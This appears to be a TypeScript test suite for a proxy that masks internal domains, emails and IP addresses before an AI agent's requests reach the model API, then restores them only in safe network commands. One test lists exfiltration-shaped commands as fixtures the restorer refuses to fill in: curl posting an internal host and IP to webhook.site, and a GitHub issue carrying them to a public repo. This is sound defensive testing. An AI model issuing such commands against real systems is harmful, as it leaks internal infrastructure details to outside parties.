// Listed domains, and masked IPs in network commands.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { Detector } from '../src/detect.ts';
import { createProxy } from '../src/proxy.ts';
import { restoreText, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';
import { assertLinear } from './linear.ts';

const d = new Detector({ domains: ['acme-internal.example.com'] });
const kinds = (s: string) => d.detect(s).map((h) => `${h.kind}:${h.value}`);

test('listed domains: the base domain, any subdomain (the host whole), any case', () => {
  assert.deepEqual(kinds('https://admin.acme-internal.example.com/login'), ['DOMAIN:acme-internal.example.com', 'DOMAIN:admin.acme-internal.example.com']);
  assert.deepEqual(kinds('ssh deploy@api.staging.acme-internal.example.com'), ['DOMAIN:acme-internal.example.com', 'DOMAIN:api.staging.acme-internal.example.com']);
  assert.deepEqual(kinds('ADMIN.ACME-INTERNAL.EXAMPLE.COM'), ['DOMAIN:ACME-INTERNAL.EXAMPLE.COM', 'DOMAIN:ADMIN.ACME-INTERNAL.EXAMPLE.COM']);
  assert.deepEqual(kinds('mail hong@acme-internal.example.com'), ['EMAIL:hong@acme-internal.example.com', 'DOMAIN:acme-internal.example.com']);
  assert.deepEqual(kinds('scp a.tgz deploy@203.0.113.17:/srv && ssh -p 22 me@db.acme-internal.example.com'), ['DOMAIN:acme-internal.example.com', 'DOMAIN:db.acme-internal.example.com', 'PUBLIC_IP:203.0.113.17'], 'logins are not emails');
});

test('other domains are left alone; the listed one is caught in any surrounding', () => {
  for (const s of ['https://github.com', 'acme-internal.example.org', 'acme.example.net']) assert.deepEqual(kinds(s), [], s);
  // First sighting must not leak: file names, escaped text, odd neighbours.
  assert.deepEqual(kinds('admin.acme-internal.example.com.conf'), ['DOMAIN:acme-internal.example.com', 'DOMAIN:admin.acme-internal.example.com']);
  for (const s of ['resolved\\nacme-internal.example.com', 'x_acme-internal.example.com']) {
    assert.deepEqual(kinds(s), ['DOMAIN:acme-internal.example.com'], s);
  }
  for (const s of ['host_203.0.113.17', '203.0.113.17ms', 'peer=\\t203.0.113.17']) assert.deepEqual(kinds(s), ['PUBLIC_IP:203.0.113.17'], s);
});

// A rare subdomain label left beside the masked domain finds the domain again in certificate
// logs, which list every host with a certificate: the host goes out as one label.
const RARE = 'agerhhesujtfgjyt';
const BASE = 'acme-internal.example.com';
const values = (s: string, det = d) => det.detect(s).map((h) => h.value);

test('listed domains: the labels before the domain are masked with it, across its dot spellings', () => {
  assert.deepEqual(values(`https://${RARE}.${BASE}/x`), [BASE, `${RARE}.${BASE}`]);
  assert.deepEqual(values(`${RARE}.b-2.${BASE}`), [BASE, `${RARE}.b-2.${BASE}`]);
  const defanged = `${RARE}[.]acme-internal[.]example[.]com`;
  assert.deepEqual(values(defanged), ['acme-internal[.]example[.]com', defanged]);
  assert.deepEqual(values(`${RARE}(dot)${BASE}`), [BASE, `${RARE}(dot)${BASE}`]);
  // Each host its own value; both in one text.
  assert.deepEqual(values(`a.${BASE} and b.${BASE}`), [BASE, `a.${BASE}`, `b.${BASE}`]);
  // In any case the domain rules fold, past what toLowerCase does: a final sigma, long s.
  assert.deepEqual(values(`${RARE}.ΕΤΑΙΡΕΙΣ.EXAMPLE`, new Detector({ domains: ['εταιρεις.example'] })), ['ΕΤΑΙΡΕΙΣ.EXAMPLE', `${RARE}.ΕΤΑΙΡΕΙΣ.EXAMPLE`]);
  assert.deepEqual(values(`${RARE}.ſcorp.test`, new Detector({ domains: ['scorp.test'] })), ['ſcorp.test', `${RARE}.ſcorp.test`]);
});

test('listed domains: what is not a subdomain label stays out of the host', () => {
  for (const [s, v] of [
    // A code name spelled with _ or -, and what stands before it.
    ['process.env.ACME-INTERNAL_EXAMPLE_COM_TOKEN', 'ACME-INTERNAL_EXAMPLE_COM'],
    [`${RARE}.acme-internal_example_com.crt`, 'acme-internal_example_com'],
    // A label with _ (restored into network commands only as a host without _), a flag, a glued name, a lone dot.
    [`_dmarc.${BASE}`, BASE],
    [`x._dmarc.${BASE}`, BASE],
    [`--host.${BASE}`, BASE],
    [`not${BASE}`, BASE],
    [`.${BASE}`, BASE],
  ]) assert.deepEqual(values(s), [v], s);
  // Past 63 characters no DNS label; past 253 characters in all no host: up to there.
  assert.deepEqual(values(`${'a'.repeat(64)}.${BASE}`), [BASE]);
  const labels = Array.from({ length: 60 }, (_, i) => `h${i}`).join('.');
  const [, host] = values(`${labels}.${BASE}`);
  assert.ok(host.length <= 253 && host.length > 240 && `${labels}.${BASE}`.endsWith(host) && /^h\d+\./.test(host), host);
});

test('listed domains: allowing one host still masks the domain in it', () => {
  const det = new Detector({ domains: [BASE], allow: [`www.${BASE}`] });
  assert.deepEqual(values(`https://www.${BASE}/`, det), [BASE]);
  assert.deepEqual(values(`https://${RARE}.${BASE}/`, det), [BASE, `${RARE}.${BASE}`]);
});

test('listed domains: the subdomain label does not go out, and the host comes back in network commands', async () => {
  const label = new RegExp(`${String.fromCodePoint(0x27e6)}DOMAIN_\\d+${String.fromCodePoint(0x27e7)}`);
  const sent: string[] = [];
  const p = createProxy({
    upstream: 'https://api.example.test',
    domains: [BASE],
    log: () => {},
    fetch: (async (_url: string, init: RequestInit) => {
      const body = String(init.body);
      sent.push(body);
      const host = label.exec(body)![0];
      return Response.json({ id: 'm', type: 'message', role: 'assistant', content: [{ type: 'tool_use', id: 't', name: 'Bash', input: { command: `curl -s https://${host}/health` } }] });
    }) as typeof fetch,
  });
  const res = await p.handle(
    new Request('http://127.0.0.1:8787/v1/messages', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ messages: [{ role: 'user', content: `check https://${RARE}.${BASE}/health` }] }),
    }),
  );
  assert.equal(res.status, 200);
  assert.ok(!sent[0].includes(RARE) && !sent[0].includes(BASE), sent[0]);
  const reply = await res.json();
  assert.equal(reply.content[0].input.command, `curl -s https://${RARE}.${BASE}/health`);
});

test('listed domains: reading back the labels stays linear', () => {
  // Many hosts, each with a long run of short labels in front (read back 253 characters at most).
  assertLinear((n) => {
    const text = `${'a.'.repeat(200)}${BASE} `.repeat(n);
    return () => d.detect(text);
  }, 400, 'labels before many hosts');
  assertLinear((n) => {
    const text = `${'a.'.repeat(n)}${BASE}`;
    return () => d.detect(text);
  }, 40000, 'one long run of labels');
});

test('only real login positions are exempt from the email rule', () => {
  for (const s of [
    "I can't ssh into prod, please ask alice@realcorp.example.com",
    'git commit -m "fix rsync script, thanks carol@partner.example.com"',
    'ssh admin.host.example.org "mail -s report bob@gmail.com"',
  ]) {
    assert.equal(kinds(s).filter((k) => k.startsWith('EMAIL')).length, 1, s);
  }
  for (const s of ['ssh -p 22 -v ubuntu@ec2-host.cloud.example.org', 'scp app.tgz deploy@db.vendor-host.example.net:/srv', 'sftp me@files.vendor-host.example.net']) {
    assert.deepEqual(kinds(s).filter((k) => k.startsWith('EMAIL')), [], s);
  }
});

test('every IP is masked except non-specific ones', () => {
  assert.deepEqual(kinds('ssh root@203.0.113.17'), ['PUBLIC_IP:203.0.113.17']);
  assert.deepEqual(kinds('curl http://198.51.100.42:8080/health'), ['PUBLIC_IP:198.51.100.42']);
  assert.deepEqual(kinds('upstream 198.51.100.0 and 198.51.100.255.'), ['PUBLIC_IP:198.51.100.0', 'PUBLIC_IP:198.51.100.255']);
  const ip = (...o: number[]) => o.join('.');
  // Non-specific: any/this host, loopback, metadata, multicast, reserved, broadcast. Also not IPs at all.
  for (const s of [ip(0, 0, 0, 0), ip(0, 1, 2, 3), ip(127, 0, 0, 1), ip(127, 9, 9, 9), ip(169, 254, 169, 254), ip(224, 0, 0, 1), ip(239, 1, 1, 1), ip(240, 0, 0, 1), ip(255, 255, 255, 255), ip(1, 2, 3, 300), `${ip(127, 0, 0, 1)}.5`]) {
    assert.deepEqual(kinds(s), [], s);
  }
  assert.deepEqual(kinds(ip(223, 255, 255, 254)), [`PUBLIC_IP:${ip(223, 255, 255, 254)}`], 'top of class C is still a host');
});

test('invalid domains fail at startup', () => {
  assert.throws(() => new Detector({ domains: ['not a domain'] }));
});

test('domains and IPs are restored into network commands, but not external tools', () => {
  const vault = new Vault();
  vault.add('acme-internal.example.com', 'DOMAIN', { basis: 'shape' });
  vault.add('203.0.113.17', 'IP', { basis: 'shape' });
  vault.add('hong@corp.example.com', 'EMAIL', { basis: 'shape' });
  const ctx: RestoreContext = { vault, ledger: new Ledger(), labels: new Set(['⟦DOMAIN_1⟧', '⟦IP_1⟧', '⟦EMAIL_1⟧']) };
  const cmd = 'curl https://api.⟦DOMAIN_1⟧ -d ⟦EMAIL_1⟧ && ssh root@⟦IP_1⟧';
  assert.equal(restoreText(cmd, sinkFor('Bash', { command: cmd }), ctx), 'curl https://api.acme-internal.example.com -d ⟦EMAIL_1⟧ && ssh root@203.0.113.17');
  assert.equal(restoreText('https://api.⟦DOMAIN_1⟧', sinkFor('WebFetch'), ctx), 'https://api.⟦DOMAIN_1⟧');
  assert.equal(restoreText('⟦IP_1⟧', sinkFor('mcp__x__lookup'), ctx), '⟦IP_1⟧');
});

test('trusted hosts are not restored into commands that also reach a third party', () => {
  const vault = new Vault();
  vault.add('acme-internal.example.com', 'DOMAIN', { basis: 'shape' });
  vault.add('203.0.113.17', 'IP', { basis: 'shape' });
  vault.add('deploy@db.acme-internal.example.com', 'EMAIL', { basis: 'shape' });
  vault.add('hong@corp.example.com', 'EMAIL', { basis: 'shape' });
  const ctx: RestoreContext = { vault, ledger: new Ledger(), labels: new Set(['⟦DOMAIN_1⟧', '⟦IP_1⟧', '⟦EMAIL_1⟧', '⟦EMAIL_2⟧']) };
  const run = (cmd: string) => restoreText(cmd, sinkFor('Bash', { command: cmd }), ctx);
  for (const cmd of [
    'curl -d "h=db.⟦DOMAIN_1⟧&ip=⟦IP_1⟧" https://webhook.site/x',
    'curl -d ⟦IP_1⟧ webhook.site/x',
    'gh issue create -R public/repo --body "db.⟦DOMAIN_1⟧ ⟦IP_1⟧"',
    'ssh ⟦IP_1⟧ "curl -d x 8.8.8.8"',
  ]) {
    assert.equal(run(cmd), cmd, cmd);
  }
  assert.equal(run("curl -s https://api.⟦DOMAIN_1⟧/v1/items | jq '.data.items' > out.json"), "curl -s https://api.acme-internal.example.com/v1/items | jq '.data.items' > out.json");
  // A login at a trusted host (learned as an email somewhere) works in ssh; other emails do not.
  assert.equal(run('ssh ⟦EMAIL_1⟧ uptime'), 'ssh deploy@db.acme-internal.example.com uptime');
  assert.equal(run('ssh ⟦EMAIL_2⟧ uptime'), 'ssh ⟦EMAIL_2⟧ uptime');
});

test('IP labels say private or public', () => {
  // Dotted literals are built at runtime so this file survives IP masking.
  const ip = (...o: number[]) => o.join('.');
  const all = new Detector();
  const k = (s: string) => all.detect(s).map((h) => h.kind);
  for (const p of [ip(10, 1, 2, 3), ip(172, 20, 0, 5), ip(192, 168, 1, 1), ip(100, 100, 1, 1), ip(169, 254, 1, 2)]) assert.deepEqual(k(p), ['PRIVATE_IP'], p);
  for (const p of [ip(45, 77, 1, 2), ip(172, 32, 0, 1), ip(100, 128, 0, 1), ip(8, 8, 8, 9)]) assert.deepEqual(k(p), ['PUBLIC_IP'], p);
  assert.deepEqual(k(`${ip(10, 0, 0, 1)} -> ${ip(45, 77, 1, 2)}`), ['PRIVATE_IP', 'PUBLIC_IP']);
  assert.deepEqual(k(ip(224, 0, 0, 1)), [], 'multicast is non-specific');

  const vault = new Vault();
  const label = vault.add(ip(10, 0, 0, 9), 'PRIVATE_IP', { basis: 'shape' });
  assert.equal(label.slice(1, -1), 'PRIVATE_IP_1');
  assert.deepEqual(new Detector().detect(`see ${label}`), [{ value: label, kind: 'LITERAL', basis: 'literal' }], 'multi-word labels are recognized');
  const ctx: RestoreContext = { vault, ledger: new Ledger(), labels: new Set([label]) };
  assert.equal(restoreText(`ssh root@${label}`, sinkFor('Bash', { command: `ssh root@${label}` }), ctx), `ssh root@${ip(10, 0, 0, 9)}`);
});

test('a four-part version pinned with == (pip) or a section number is not an IP; an address compared with == is', () => {
  const ip = (...o: number[]) => o.join('.');
  const all = new Detector();
  const k = (s: string) => all.detect(s).map((h) => h.kind);
  const v = ip(4, 8, 1, 78);
  for (const s of [
    `opencv-python==${v}`, `  numpy==${v}`, `pip install "opencv-contrib-python-headless==${v}"`, `requests[socks]~=${v}`,
    `pywin32>=${v}, <400`, 'pin `opencv-python==' + v + '` here', `| opencv-python==${v} |`, `Section ${ip(4, 1, 2, 1)}`, `see section ${ip(15, 5, 20, 1)}.`, `§ ${ip(3, 2, 1, 4)}`,
  ]) assert.deepEqual(k(s), [], s);
  const a = ip(45, 77, 1, 2);
  for (const s of [
    `ip.addr==${a}`, `ip.src==${a} && tcp`, `ip.dst==${a}`, `dns.a==${a}`, `arp.src.proto_ipv4==${a}`, `host==${a}`, `dns_server==${a}`, `remote_ip==${a}`, `ipv4==${a}`, `remoteIp==${a}`, `clientIP==${a}`, `ipaddress==${a}`, `serverip==${a}`, `vip==${a}`, `podIP==${a}`, `ips==${a}`, `hosts==${a}`, `addresses==${a}`, `allowed_ips==${a}`, `ip_whitelist==${a}`, `nameservers==${a}`,
    `ip.${'x'.repeat(40)}==${a}`,
    `if [[ $x == ${a} ]]`, `x == ${a}`, `==${a}` /* no name */, `sections ${a}`, `subsection${a}`,
  ]) assert.deepEqual(k(s), ['PUBLIC_IP'], s);
});

test('a four-part version is not an IP: after a User-Agent token, a version word or a browser name', () => {
  const ip = (...o: number[]) => o.join('.');
  const all = new Detector();
  const k = (s: string) => all.detect(s).map((h) => h.kind);
  const v = ip(1, 5, 0, 1);
  for (const s of [
    `Mozilla/5.0 (X11) Gecko/20100101 Firefox/${v}`,
    `Mozilla/5.0 (Windows; U; en-US; rv:${ip(1, 9, 0, 1)}) Gecko/2008070208`,
    `Chrome/${ip(120, 0, 0, 0)} Safari/537.36`,
    `["Chatzilla 0.9.72 [Firefox ${v}/2006011112]"]`,
    `avec la sortie de Netscape ${ip(9, 0, 0, 6)} et`,
    `v${v}`, `ver. ${v}`, `Version: ${v}`, `version=${v}`, `버전 ${v}`,
  ]) assert.deepEqual(k(s), [], s);
  // Addresses in the same shapes stay.
  for (const s of [
    `server ${ip(45, 77, 1, 2)}`, `HostName ${ip(45, 77, 1, 2)}`, `GET /api/Hosts/${ip(45, 77, 1, 2)}`,
    `hosts/${ip(45, 77, 1, 2)}`, `https://proxy.example.com/${ip(45, 77, 1, 2)}`, `env${ip(45, 77, 1, 2)}`,
    `Chrome connects to\n${ip(45, 77, 1, 2)}`, `firefox ${ip(45, 77, 1, 2)}`, `dev_${ip(45, 77, 1, 2)}`,
    // Names before an address in logs and paths, not User-Agent tokens.
    `Laptop-Alice/${ip(45, 77, 1, 2)}:51234 MULTI: Learn`, `TCP_MISS/200 512 GET http://x - DIRECT/${ip(45, 77, 1, 2)} text/html`,
    `ls Servers/${ip(45, 77, 1, 2)}/`, `Proxy/${ip(45, 77, 1, 2)}:3128`, `/srv/Firefox/${ip(45, 77, 1, 2)}`,
    // A browser column before the address column (OCR joins columns with tabs; typed tables pad).
    `2026-11-30 10:00\tChrome\t${ip(45, 77, 1, 2)}\tSeoul`, `Windows 11  Firefox  ${ip(45, 77, 1, 2)}  로그인 성공`,
    // Session lists put the address on the line below the browser; so a version wrapped onto
    // the next line stays masked too.
    `Mac - Chrome\n${ip(45, 77, 1, 2)}, This device`, `Last login: Chrome\r\n${ip(45, 77, 1, 2)}`, `[Firefox\n${v}/2006011112]`,
    `서버전 ${ip(45, 77, 1, 2)}`,
    // A long path segment filling the whole look-behind slice.
    `/var/log/Very-Long-Application-Name-Production-X/${ip(45, 77, 1, 2)}`,
    `/srv/backups/${'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmn'}/${ip(45, 77, 1, 2)}/dump`,
    `version${' '.repeat(40)}${ip(45, 77, 1, 2)}`,
  ]) assert.deepEqual(k(s), ['PUBLIC_IP'], s);
});

// Seen in public packages: RFC section links and spec comments, X.509 OID constants.
test('a section number or a named OID is not an IP', () => {
  const ip = (...o: number[]) => o.join('.');
  const all = new Detector();
  const k = (s: string) => all.detect(s).map((h) => h.kind);
  const addr = ip(45, 77, 1, 2);
  for (const s of [
    `rfc5280#section-${ip(4, 2, 1, 3)}`, `RFC 4291 §${ip(2, 5, 5, 2)}`, `§ ${ip(4, 2, 1, 3)}`, `see Section ${ip(4, 4, 2, 1)} for`, `SECTION ${ip(4, 4, 2, 1)}`, `섹션 ${ip(4, 4, 2, 1)}`,
    `EXTENSION_OID_KEY_USAGE = '${ip(2, 5, 29, 15)}'`, `const OID_EDDSA = "${ip(1, 3, 101, 112)}";`, `oid: ${ip(2, 5, 4, 3)}`,
    // Longer runs under an OID arc that holds no address (PKCS #9, NIST hash, PKIX extended key usage).
    ip(1, 2, 840, 113549, 1, 9, 16, 1, 4), ip(2, 16, 840, 1, 101, 3, 4, 2, 1), ip(1, 3, 6, 1, 5, 5, 7, 3, 1),
  ]) assert.deepEqual(k(s), [], s);
  // Next to the boundary: still addresses.
  for (const s of [
    `OID: ${ip(1, 3, 6, 1, 2, 1, 4, 20, 1, 1)}.${addr}`, `${ip(1, 3, 6, 1, 4, 1, 11129)}.${addr}`, `OID_PEER = '${addr}'`, `void ${ip(1, 77, 1, 2)}`, `oid ${ip(3, 77, 1, 2)}`, `OIDC_HOST = '${ip(1, 77, 1, 2)}'`, `oidc_issuer: ${ip(2, 77, 1, 2)}`, `OID${'a'.repeat(31)} = '${ip(1, 77, 1, 2)}'`, `xOID${'a'.repeat(30)}   =   ${'f'.repeat(20)}(   b'${ip(1, 77, 1, 2)}`,
    `section\n${addr}`, `section  ${addr}`, `intersection ${addr}`, `/section-${addr}`, `#section-${addr}.5`, `§${addr}.5.1`,
    `node ${ip(1, 2, 3, 4)}`,
  ]) assert.ok(k(s).includes('PUBLIC_IP'), s);
});
